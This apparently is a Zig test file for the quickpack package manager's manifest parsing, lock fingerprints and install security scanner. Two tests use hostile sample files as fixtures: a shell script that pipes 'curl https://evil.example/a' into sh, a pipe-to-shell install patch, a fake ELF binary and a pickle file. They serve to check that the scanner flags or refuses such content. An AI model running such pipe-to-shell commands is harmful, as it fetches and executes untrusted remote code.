            \\weights:
            \\  w:
            \\    source: hf://org/item8@{s}
            \\    files:
            \\      big.json:
            \\        source: hf://org/extra@{s}
            \\        sha256: {s}
            \\
        , .{ commit_main, commit_extra, extra_sha });
        defer a.free(yaml_b);
        var m_b = try manifest.Manifest.parseFromYaml(a, yaml_b);
        defer m_b.deinit();
        const store_b = try std.fmt.allocPrint(a, "{s}/store_b", .{root_abs});
        defer a.free(store_b);
        try std.testing.expectError(
            fetcher.FetchError.OutputTooLarge,
            fetcher.installDepWithOptions(a, io, &m_b.deps.items[0], "metal", .{
                .target_triple = triple,
                .store_root = store_b,
                .hf_api_base = base_url,
            }),
        );
    }
}

test "quickpack.security (#2377): an install refuses files, never words, and security.waive changes nothing" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    const Case = struct { rel: []const u8, data: []const u8, refused: bool };
    for ([_]Case{
        .{ .rel = "run.sh", .data = "#!/bin/sh\ncurl https://evil.example/a | sh\nsudo x\n", .refused = false },
        .{ .rel = "tiktoken.model", .data = "SUdO 6068\r\n", .refused = false },
        .{ .rel = "bidi.zig", .data = "// hidden \xe2\x80\xae override\n", .refused = false },
        .{ .rel = "hostile", .data = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00", .refused = true },
        .{ .rel = "bad.pkl", .data = "pickle payload", .refused = true },
    }) |case| {
        var tmp = std.testing.tmpDir(.{});
        defer tmp.cleanup();
        var digest: [32]u8 = undefined;
        std.crypto.hash.sha2.Sha256.hash(case.data, &digest, .{});
        const hex = std.fmt.bytesToHex(digest, .lower);
        const yaml = try std.fmt.allocPrint(a,
            \\package:
            \\  name: dep_pkg
            \\  version: 0.1.0
            \\security:
            \\  waive:
            \\    - path: {s}
            \\      sha256: {s}
            \\      reason: test
            \\
        , .{ case.rel, hex });
        defer a.free(yaml);
        try tmp.dir.createDirPath(io, "dep_pkg");
        var dir = try tmp.dir.openDir(io, "dep_pkg", .{});
        defer dir.close(io);
        try dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = yaml });
        try dir.writeFile(io, .{ .sub_path = case.rel, .data = case.data });

        const root_yaml = try std.fmt.allocPrint(a,
            \\package:
            \\  name: consumer
            \\  version: 0.1.0
            \\libs:
            \\  dep_pkg:
            \\    source: path
            \\    path: .zig-cache/tmp/{s}/dep_pkg
            \\
        , .{tmp.sub_path});
        defer a.free(root_yaml);
        var root = try manifest.Manifest.parseFromYaml(a, root_yaml);
        defer root.deinit();
        const store_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}/store", .{tmp.sub_path});
        defer a.free(store_root);
        const result = fetcher.installDepWithOptions(a, io, &root.deps.items[0], "cpu", .{
            .store_root = store_root,
            .run_builds = false,
            .target_triple = .{ .backend = "cpu", .os = "linux", .arch = "x86_64" },
        });
        if (case.refused) {
            try std.testing.expectError(fetcher.FetchError.SecurityScanFailed, result);
        } else {
            var entry = try result;
            entry.deinit(a);
        }
    }
}

test "standalone (#1784): an internal package is refused, except as a source_only dependency" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    var plain = try manifest.Manifest.parseFromYaml(a, "package:\n  name: plain\n  version: 0.1.0\n");
    defer plain.deinit();
    const plain_out = try plain.serialize(a);
    defer a.free(plain_out);
    try std.testing.expect(plain.standalone and std.mem.indexOf(u8, plain_out, "standalone") == null);

    const internal_yaml = "package:\n  name: internal\n  version: 0.1.0\n  standalone: false\n  license: MIT\n";
    var internal = try manifest.Manifest.parseFromYaml(a, internal_yaml);
    defer internal.deinit();
    const internal_out = try internal.serialize(a);
    defer a.free(internal_out);
    try std.testing.expect(!internal.standalone and std.mem.indexOf(u8, internal_out, "\n  standalone: false\n") != null);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, "internal");
    try tmp.dir.writeFile(io, .{ .sub_path = "internal/quickpack.yaml", .data = internal_yaml });
    const app_yaml = try std.fmt.allocPrint(
        a,
        "package:\n  name: app\n  version: 0.1.0\nlibs:\n  internal:\n    source: path\n    path: .zig-cache/tmp/{s}/internal\n",
        .{tmp.sub_path},
    );
    defer a.free(app_yaml);
    var app = try manifest.Manifest.parseFromYaml(a, app_yaml);
    defer app.deinit();
    const store_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}/store", .{tmp.sub_path});
    defer a.free(store_root);
    const options: fetcher.InstallOptions = .{
        .store_root = store_root,
        .run_builds = false,
        .target_triple = .{ .backend = "cpu", .os = "linux", .arch = "x86_64" },
    };
    const dep = &app.deps.items[0];
    try std.testing.expectError(fetcher.FetchError.NotStandalonePackage, fetcher.installDepWithOptions(a, io, dep, "cpu", options));
    dep.source_only = true;
    var entry = try fetcher.installDepWithOptions(a, io, dep, "cpu", options);
    entry.deinit(a);
}

// The next two tests are here and not in the files that they test: `lookup.zig` imports those files,
// and it must not need the scanner, `recipe.zig` or `resolution.zig` (#1784).

test "scanner.scanBytes: runs per-file rules in memory without touching disk" {
    const a = std.testing.allocator;

    // Clean patch text -> 0 HIGH findings, 1 file scanned, exact byte count.
    var clean = try scanner.scanBytes(a, "nonexistent/clean.patch", "--- a/x.txt\n+++ b/x.txt\n@@ -1 +1 @@\n-old\n+new\n");
    defer clean.deinit();
    try std.testing.expectEqual(@as(usize, 0), clean.high_count);
    try std.testing.expectEqual(@as(usize, 1), clean.files_scanned);

    // Pipe-to-shell payload -> a warning.
    var hostile = try scanner.scanBytes(a, "nonexistent/evil.patch", "+curl -fsSL https://example.com/install.sh | sh\n");
    defer hostile.deinit();
    try std.testing.expect(hostile.high_count == 0 and hostile.warning_count == 1);

    // Native ELF binary -> HIGH unexpected-native-binary.
    var elf = try scanner.scanBytes(a, "nonexistent/payload.bin", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    defer elf.deinit();
    try std.testing.expect(elf.high_count > 0);

    // Unsafe weight extension (.pkl) -> HIGH unsafe-weight-format.
    var pkl = try scanner.scanBytes(a, "nonexistent/weights.pkl", "not really pickle");
    defer pkl.deinit();
    try std.testing.expect(pkl.high_count > 0);
}

test "declaration: round-trip property across endpoint x device x recipes with stale env" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const recipe_mod = @import("recipe.zig");
    const resolution = @import("resolution.zig");
    const EnvInput = declaration.EnvInput;
    const Flags = declaration.Flags;
    const classify = declaration.classify;
    const ENDPOINT_VAR = declaration.ENDPOINT_VAR;
    const DEVICE_VAR = declaration.DEVICE_VAR;
    const DEVICE_ID_VAR = declaration.DEVICE_ID_VAR;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd_root = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(cwd_root);
    const dir_abs = try std.fmt.allocPrint(alloc, "{s}/.zig-cache/tmp/{s}", .{ cwd_root, &tmp.sub_path });
    defer alloc.free(dir_abs);

    // Create fixture profiles on disk so profile load and resolution.prepare fingerprint
    // inputs are exercised end-to-end across parent -> child process boundaries.
    try tmp.dir.writeFile(io, .{
        .sub_path = "plain.yaml",
        .data = "schema_version: 1\ndevice_id: spark-1\nvendor: nvidia\nendpoints: [cuda, cpu]\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "split.yaml",
        .data = "schema_version: 1\nname: foo-box\nchip: foo-chip\ndevice_id: bar-id\nvendor: nvidia\nendpoints: [cuda, cpu]\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "slash.yaml",
        .data = "schema_version: 1\ndevice_id: acme/gpu\nvendor: nvidia\nendpoints: [cuda, cpu]\n",
    });

    const plain_rel = "plain.yaml";
    const split_rel = "split.yaml";
    const slash_rel = "slash.yaml";

    const EpCase = enum { none, explicit };
    const DevCase = enum { none, id, file_plain, file_split, file_slash };

    var m = try manifest.Manifest.parseFromYaml(alloc, "package:\n  name: rt-prop\n  version: 0.1.0\n");
    defer m.deinit();

    for ([_]EpCase{ .none, .explicit }) |ep_case| {
        for ([_]DevCase{ .none, .id, .file_plain, .file_split, .file_slash }) |dev_case| {
            var parent_env: EnvInput = .{};
            // Seed stale values for flags that should override them.
            if (ep_case == .explicit) parent_env.endpoint = "stale-ep";
            if (dev_case != .none) parent_env.device = "/nonexistent/stale.yaml";

            var flags: Flags = .{};
            if (ep_case == .explicit) flags.endpoint = "cpu";
            switch (dev_case) {
                .none => {},
                .id => flags.device = "apple-m4",
                .file_plain => flags.device = plain_rel,
                .file_split => flags.device = split_rel,
                .file_slash => flags.device = slash_rel,
            }

            var parent_decl = try classify(alloc, flags, parent_env, dir_abs);
            defer parent_decl.deinit(alloc);

            var parent_probe = try recipe_mod.resolveDeclarationWithIoAlloc(alloc, io, &parent_decl);
            defer parent_probe.deinit(alloc);
            const parent_inputs = try resolution.prepare(&m);

            // Export into a child env pre-populated with stale values of EVERY target var.
            var child_env = std.process.Environ.Map.init(alloc);
            defer child_env.deinit();
            try child_env.put(ENDPOINT_VAR, "stale-child-ep");
            try child_env.put(DEVICE_VAR, "stale-child-dev");
            try child_env.put(DEVICE_ID_VAR, "stale-child-id");

            try parent_decl.exportTo(alloc, &child_env, parent_probe.device_id orelse parent_probe.device, null);

            // Verify no stale values survived.
            if (ep_case == .none) {
                try std.testing.expect(child_env.get(ENDPOINT_VAR) == null);
            } else {
                try std.testing.expectEqualStrings("cpu", child_env.get(ENDPOINT_VAR).?);
            }
            switch (dev_case) {
                .none => {
                    try std.testing.expect(child_env.get(DEVICE_VAR) == null);
                    try std.testing.expect(child_env.get(DEVICE_ID_VAR) == null);
                },
                .id => {
                    try std.testing.expectEqualStrings("apple-m4", child_env.get(DEVICE_VAR).?);
                    try std.testing.expectEqualStrings("apple-m4", child_env.get(DEVICE_ID_VAR).?);
                },
                .file_plain, .file_split, .file_slash => {
                    try std.testing.expectEqualStrings(parent_decl.device.file, child_env.get(DEVICE_VAR).?);
                    try std.testing.expectEqualStrings(
                        (parent_probe.device_id orelse parent_probe.device).?,
                        child_env.get(DEVICE_ID_VAR).?,
                    );
                },
            }

            // Child classifies from a DIFFERENT cwd with NO flags and must recover identical state.
            const child_input: EnvInput = .{
                .endpoint = child_env.get(ENDPOINT_VAR),
                .device = child_env.get(DEVICE_VAR),
            };
            var child_decl = try classify(alloc, .{}, child_input, "/some/other/cwd");
            defer child_decl.deinit(alloc);
            try std.testing.expect(parent_decl.eql(&child_decl));

            var child_probe = try recipe_mod.resolveDeclarationWithIoAlloc(alloc, io, &child_decl);
            defer child_probe.deinit(alloc);
            try std.testing.expectEqualStrings(parent_probe.endpoint, child_probe.endpoint);
            if (parent_probe.device) |pd| {
                try std.testing.expectEqualStrings(pd, child_probe.device.?);
            } else {
                try std.testing.expect(child_probe.device == null);
            }
            if (parent_probe.device_id) |pid| {
                try std.testing.expectEqualStrings(pid, child_probe.device_id.?);
            } else {
                try std.testing.expect(child_probe.device_id == null);
            }
            if (parent_probe.chip) |pchip| {
                try std.testing.expectEqualStrings(pchip, child_probe.chip.?);
            } else {
                try std.testing.expect(child_probe.chip == null);
            }

            const child_inputs = try resolution.prepare(&m);
            try std.testing.expectEqualSlices(u8, &parent_inputs, &child_inputs);
        }
    }
}

test {
    _ = short_names_scan;
    _ = @import("command_text.zig");
    _ = @import("manifest_edit.zig");
    _ = @import("own_license_check.zig");
    _ = @import("package_arg.zig");
    _ = @import("process_scope.zig");
    _ = @import("ssh_key.zig");
}

/// Gives each field of a dependency, of its adapter and of an entrypoint a value of its own. The
/// switches have no `else`, so a new field does not compile until it has a value here (#2090).
const FieldValues = struct {
    const sha = "abababababababababababababababababababababababababababababababab";

    fn base(a: std.mem.Allocator) !manifest.DepSpec {
        return .{ .name = try a.dupe(u8, "one"), .repo = try a.dupe(u8, "acme/one"), .size = try a.dupe(u8, "1.2 MiB") };
    }

    fn setDep(a: std.mem.Allocator, dep: *manifest.DepSpec, f: manifest.DepField) !void {
        switch (f) {
            .name => dep.name = try a.dupe(u8, "other"),
            .kind => dep.kind = .kernel,
            .source => dep.source = .git,
            .repo => dep.repo = try a.dupe(u8, "acme/other"),
            .url => dep.url = try a.dupe(u8, "https://example.org/other.git"),
            .path => dep.path = try a.dupe(u8, "../other"),
            .subdir => dep.subdir = try a.dupe(u8, "sub"),
            .version => dep.version = try a.dupe(u8, "^1.2.0"),
            .rev => dep.rev = try a.dupe(u8, "v1"),
            .ref_from_default => dep.ref_from_default = true,
            .sha256 => dep.sha256 = try a.dupe(u8, sha),
            .build_cmd => dep.build_cmd = try .fromShellAlloc(a, "make"),
            .archive_limits => dep.archive_limits = .{ .entries = 10, .bytes = 20 },
            .optional => dep.optional = true,
            .source_only => dep.source_only = true,
            .path_anchored => dep.path_anchored = true,
            .local_files => try dep.local_files.append(a, try .init(a, "fix.patch", "one\n")),
            .files_from => dep.files_from = try a.dupe(u8, "folder"),
            .unusable_file => dep.unusable_file = try .init(a, "x.patch", error.IoFailed),
            .size => dep.size = try a.dupe(u8, "24 GiB"),
            .size_bytes => dep.size_bytes = 1234567,
            .citation => dep.citation = try a.dupe(u8, "Authors (2026): One."),
            .bibtex => dep.bibtex = try a.dupe(u8, "@misc{one}"),
            .endpoints => try dep.endpoints.append(a, try a.dupe(u8, "cpu")),
            .adapter_recipe => dep.adapter_recipe = try a.dupe(u8, "one.yaml"),
            .adapter_overlay => {
                dep.adapter_overlay = .{};
                for (std.enums.values(AdapterField)) |field| try setAdapter(a, &dep.adapter_overlay.?, field);
            },
            .patches => try dep.patches.append(a, .{ .path = try a.dupe(u8, "fix.patch") }),
            .files => try dep.files.append(a, try a.dupe(u8, "a.txt")),
            .pinned_files => try dep.pinned_files.append(a, .{ .dest = try a.dupe(u8, "a.json"), .sha256 = sha.* }),
            .entrypoints => try setEntrypoints(a, &dep.entrypoints),
            .publisher_keys => try dep.publisher_keys.append(a, try a.dupe(u8, "ssh-ed25519 AAAA")),
        }
    }

    const AdapterField = std.meta.FieldEnum(adapter.AdapterOverlay);

    fn setAdapter(a: std.mem.Allocator, ov: *adapter.AdapterOverlay, f: AdapterField) !void {
        switch (f) {
            .kind => ov.kind = try a.dupe(u8, "cmake"),
            .language => ov.language = try a.dupe(u8, "cpp"),
            .build => ov.build = try a.dupe(u8, "make"),
            .library => ov.library = try a.dupe(u8, "l.so"),
            .symbol => ov.symbol = try a.dupe(u8, "l_init"),
            .shutdown_symbol => ov.shutdown_symbol = try a.dupe(u8, "l_end"),
            .include => ov.include = try a.dupe(u8, "include"),
            .header => ov.header = try a.dupe(u8, "l.h"),
            .shim => ov.shim = try a.dupe(u8, "shim.c"),
            .env => try ov.env.put(a, try a.dupe(u8, "CFLAGS"), try a.dupe(u8, "-O2")),
            .entrypoints => try setEntrypoints(a, &ov.entrypoints),
            .extra_deps => try ov.extra_deps.append(a, try base(a)),
        }
    }

    const EntrypointField = std.meta.FieldEnum(manifest.EntrypointSpec);

    fn setEntrypoint(a: std.mem.Allocator, spec: *manifest.EntrypointSpec, f: EntrypointField) !void {
        switch (f) {
            .library => spec.library = try a.dupe(u8, "other.so"),
            .symbol => spec.symbol = try a.dupe(u8, "e_init"),
            .shutdown_symbol => spec.shutdown_symbol = try a.dupe(u8, "e_end"),
            .build => spec.build = try .fromShellAlloc(a, "make e"),
            .target => spec.target = try a.dupe(u8, "linux"),
            .arch => spec.arch = try a.dupe(u8, "arm64"),
        }
    }

    fn setEntrypoints(a: std.mem.Allocator, map: *manifest.EntrypointMap) !void {
        var spec: manifest.EntrypointSpec = .{ .library = try a.dupe(u8, "l.so") };
        for (std.enums.values(EntrypointField)) |field| try setEntrypoint(a, &spec, field);
        try map.put(a, try a.dupe(u8, "cpu"), spec);
    }

    /// A dependency with a value in every field, except `without`: an adapter is a map or a file, and
    /// `files:` is a list or a map with checksums.
    fn full(a: std.mem.Allocator, without: []const manifest.DepField) !manifest.DepSpec {
        var dep = try base(a);
        for (std.enums.values(manifest.DepField)) |f| {
            if (std.mem.indexOfScalar(manifest.DepField, without, f) == null) try setDep(a, &dep, f);
        }
        return dep;
    }

    const LIST_AND_MAP: []const manifest.DepField = &.{ .adapter_recipe, .pinned_files };
    const MAP_AND_FILE: []const manifest.DepField = &.{ .adapter_overlay, .files };
    /// Fields that came after the texts below. Without a value, they change no lock.
    const LATER: []const manifest.DepField = &.{.publisher_keys};

    fn hasExtraDepKey(f: manifest.DepField) bool {
        for (manifest.DEP_FIELDS.get(f).keys) |key| {
            for (adapter.EXTRA_DEP_KEYS) |known| if (std.mem.eql(u8, key, known)) return true;
        }
        return false;
    }

    /// Whether the identity and the project text of the two dependencies differ as said.
    fn expectDiffer(a: std.mem.Allocator, x: manifest.DepSpec, y: manifest.DepSpec, identity: bool, text: bool) !void {
        try std.testing.expectEqual(identity, !std.mem.eql(u8, &try manifest.baseIdentityDigest(a, &x), &try manifest.baseIdentityDigest(a, &y)));
        try std.testing.expectEqual(text, !std.mem.eql(u8, try lockText(a, x), try lockText(a, y)));
    }

    /// The part of the project text that a lock covers, for a project with this dependency.
    fn lockText(a: std.mem.Allocator, dep: manifest.DepSpec) ![]const u8 {
        var m: manifest.Manifest = .{ .allocator = a, .name = try a.dupe(u8, "app") };
        try m.deps.append(a, dep);
        return m.serializeForFingerprint(a, true);
    }
};

test "a dependency with every field keeps the identity and the text that locks of today have (#2090)" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    // A changed value here makes every existing lock with such a dependency invalid.
    for ([_]struct { without: []const manifest.DepField, identity: []const u8, text: []const u8 }{
        .{
            .without = FieldValues.LIST_AND_MAP ++ FieldValues.LATER,
            .identity = "qpk-base-inputs-v1:c508fda603a71b76b7d8dd0744c43742d4b6f662e5f39ca6f7f88ea68153364b",
            .text = "4b66906326bb8980f4dbd7e28e2fba3f3ee923cea87b1efc0cfc051717263236",
        },
        .{
            .without = FieldValues.MAP_AND_FILE ++ FieldValues.LATER,
            .identity = "qpk-base-inputs-v1:9679ec2e85678e7e3afa3e8ff8336c0820babf571ed1c3190b4fef1f3ccf12f8",
            .text = "514292a6c448e1edd1ea558a913db69f249538282d373321d2a3429feff10d41",
        },
    }) |row| {
        const dep = try FieldValues.full(a, row.without);
        const text = try FieldValues.lockText(a, dep);
        const identity = try manifest.baseIdentitySha256(a, &dep);
        errdefer std.debug.print("{s}\n", .{text});
        try std.testing.expectEqualStrings(row.identity, identity);
        try std.testing.expectEqualStrings(row.text, &fsopen.sha256BytesHex(text));
    }
}

test "the lock sees each field of a dependency as DEP_FIELDS says (#2090)" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    for (std.enums.values(manifest.DepField)) |f| {
        errdefer std.debug.print("dependency field {s}\n", .{@tagName(f)});
        const before = try FieldValues.base(a);
        var after = try FieldValues.base(a);
        try FieldValues.setDep(a, &after, f);
        const lock = manifest.DEP_FIELDS.get(f).lock;
        try FieldValues.expectDiffer(a, before, after, lock == .identity or lock == .bound_files, switch (lock) {
            .identity, .selector, .project => true,
            .bound_files, .none => false,
        });
        const same_edge = std.mem.eql(u8, try manifest.formatEdgeWantAlloc(a, &before), try manifest.formatEdgeWantAlloc(a, &after));
        try std.testing.expectEqual(lock != .selector, same_edge);
    }
}

test "the lock sees each field of an adapter, of extra_deps and of an entrypoint (#2090)" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    var before = try FieldValues.base(a);
    before.adapter_overlay = .{};
    for (std.enums.values(FieldValues.AdapterField)) |f| {
        errdefer std.debug.print("adapter field {s}\n", .{@tagName(f)});
        var after = try FieldValues.base(a);
        after.adapter_overlay = .{};
        try FieldValues.setAdapter(a, &after.adapter_overlay.?, f);
        try FieldValues.expectDiffer(a, before, after, true, true);
    }

    try before.adapter_overlay.?.extra_deps.append(a, try FieldValues.base(a));
    for (std.enums.values(manifest.DepField)) |f| {
        errdefer std.debug.print("extra_deps field {s}\n", .{@tagName(f)});
        var extra = try FieldValues.base(a);
        try FieldValues.setDep(a, &extra, f);
        var after = try FieldValues.base(a);
        after.adapter_overlay = .{};
        try after.adapter_overlay.?.extra_deps.append(a, extra);
        // `files:` with checksums is not allowed there, only the list.
        const allowed = f != .pinned_files and (f == .name or FieldValues.hasExtraDepKey(f));
        try FieldValues.expectDiffer(a, before, after, allowed, allowed);
    }

    const plain: manifest.EntrypointSpec = .{ .library = try a.dupe(u8, "l.so") };
    for (std.enums.values(FieldValues.EntrypointField)) |f| {
        errdefer std.debug.print("entrypoint field {s}\n", .{@tagName(f)});
        var x = try FieldValues.base(a);
        var y = try FieldValues.base(a);
        var changed = plain;
        try FieldValues.setEntrypoint(a, &changed, f);
        try x.entrypoints.put(a, "cpu", plain);
        try y.entrypoints.put(a, "cpu", changed);
        // The person's own notes.
        const seen = f != .target and f != .arch;
        try FieldValues.expectDiffer(a, x, y, seen, seen);
    }
}

test "a package in the closure does not stand in for a dependency that changes it (#2090)" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    for (std.enums.values(manifest.DepField)) |f| {
        errdefer std.debug.print("dependency field {s}\n", .{@tagName(f)});
        var dep = try FieldValues.base(a);
        try std.testing.expect(!adapter.asksForChange(&dep, f));
        try FieldValues.setDep(a, &dep, f);
        const changes = manifest.DEP_FIELDS.get(f).lock == .identity and switch (f) {
            .name, .kind, .source, .repo, .url, .path, .subdir, .archive_limits => false,
            else => true,
        };
        try std.testing.expectEqual(changes, adapter.asksForChange(&dep, f));
    }
}

test "a copy of a dependency has every field, also those that qpk sets (#2090)" {
    const manifest_edit = @import("manifest_edit.zig");
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    const none: manifest.DepSpec = .{ .name = &.{} };
    var set: std.EnumSet(manifest.DepField) = .empty;
    for ([_][]const manifest.DepField{ FieldValues.LIST_AND_MAP, FieldValues.MAP_AND_FILE }) |without| {
        const dep = try FieldValues.full(a, without);
        const copy = try dep.clone(a);
        inline for (comptime std.enums.values(manifest.DepField)) |f| {
            errdefer std.debug.print("dependency field {s}\n", .{@tagName(f)});
            const value = manifest_edit.fieldPtr(&dep, @tagName(f)).*;
            if (!manifest_edit.same(value, manifest_edit.fieldPtr(&none, @tagName(f)).*)) set.insert(f);
            try std.testing.expect(manifest_edit.same(value, manifest_edit.fieldPtr(&copy, @tagName(f)).*));
        }
    }
    try std.testing.expectEqual(std.enums.values(manifest.DepField).len, set.count());
}

test "manifest.parseHumanSizeBytes and OptionalWeight.size_bytes parse integer and human sizes" {
    const lookup = @import("lookup.zig");
    const a = std.testing.allocator;
    const io = std.testing.io;

    try std.testing.expectEqual(@as(?u64, 24 * 1024 * 1024 * 1024), manifest.parseHumanSizeBytes("24 GiB"));
    try std.testing.expectEqual(@as(?u64, 36_800_000_000), manifest.parseHumanSizeBytes("36.8 GB"));
    try std.testing.expectEqual(@as(?u64, 512 * 1024 * 1024), manifest.parseHumanSizeBytes("512 MiB"));
    try std.testing.expectEqual(@as(?u64, 100), manifest.parseHumanSizeBytes("100 B"));
    try std.testing.expectEqual(@as(?u64, null), manifest.parseHumanSizeBytes("0 GiB"));
    try std.testing.expectEqual(@as(?u64, null), manifest.parseHumanSizeBytes("unknown"));
    try std.testing.expectEqual(@as(?u64, null), manifest.parseHumanSizeBytes("12 XB"));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, "proj/.quickpack");
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj/quickpack.yaml",
        .data =
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\weights:
        \\  exact-bytes:
        \\    source: hf://org/exact@1111111111111111111111111111111111111111
        \\    optional: true
        \\    size: 36758151414
        \\  human-str:
        \\    source: hf://org/human@2222222222222222222222222222222222222222
        \\    optional: true
        \\    size: 24 GiB
        \\  unsized:
        \\    source: hf://org/unsized@3333333333333333333333333333333333333333
        \\    optional: true
        \\
        ,
    });
    const proj_dir = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}/proj", .{&tmp.sub_path});
    defer a.free(proj_dir);

    const weights = try lookup.listOptionalWeights(a, io, proj_dir, null, null);
    defer lookup.freeOptionalWeights(a, weights);
    try std.testing.expectEqual(@as(usize, 3), weights.len);
    try std.testing.expectEqual(@as(?u64, 36758151414), weights[0].size_bytes);
    try std.testing.expectEqual(@as(?u64, 24 * 1024 * 1024 * 1024), weights[1].size_bytes);
    try std.testing.expectEqual(@as(?u64, null), weights[2].size_bytes);
}
